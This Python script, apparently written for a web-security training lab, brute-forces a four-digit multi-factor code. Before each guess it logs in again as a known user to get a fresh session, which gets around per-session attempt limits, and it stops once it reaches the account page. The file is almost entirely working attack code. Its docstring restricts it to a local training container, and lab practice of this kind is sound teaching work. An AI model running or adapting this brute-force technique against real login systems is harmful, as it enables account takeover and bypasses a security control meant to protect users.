"""Reproduce the Lab 2 workflow without Burp.

The script intentionally performs the equivalent of a Burp Session Handling
Macro before every MFA candidate: GET /login, POST /login, GET /login2, then
POST /login2. Run it only against the local training container.
"""

import sys

import requests


BASE_URL = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:3215"


def new_pre_authentication_session(session):
    session.get(f"{BASE_URL}/login", timeout=5)
    login = session.post(
        f"{BASE_URL}/login",
        data={"username": "carlos", "password": "montoya"},
        allow_redirects=False,
        timeout=5,
    )
    if login.status_code != 302:
        raise RuntimeError(f"Login failed: HTTP {login.status_code}")

    second_factor_page = session.get(
        f"{BASE_URL}/login2",
        allow_redirects=False,
        timeout=5,
    )
    if second_factor_page.status_code != 200:
        raise RuntimeError(
            f"MFA page was not reached: HTTP {second_factor_page.status_code}"
        )


def main():
    for number in range(10000):
        with requests.Session() as session:
            new_pre_authentication_session(session)
            response = session.post(
                f"{BASE_URL}/login2",
                data={"mfa-code": f"{number:04d}"},
                allow_redirects=False,
                timeout=5,
            )

            if response.status_code == 302 and response.headers.get("Location") == "/my-account":
                account = session.get(f"{BASE_URL}/my-account", timeout=5)
                print(f"[+] MFA code found: {number:04d}")
                print(f"[+] Account response: HTTP {account.status_code}")
                return

        if number % 500 == 0:
            print(f"[*] Tested through {number:04d}")

    raise SystemExit("[-] Code was not found")


if __name__ == "__main__":
    main()
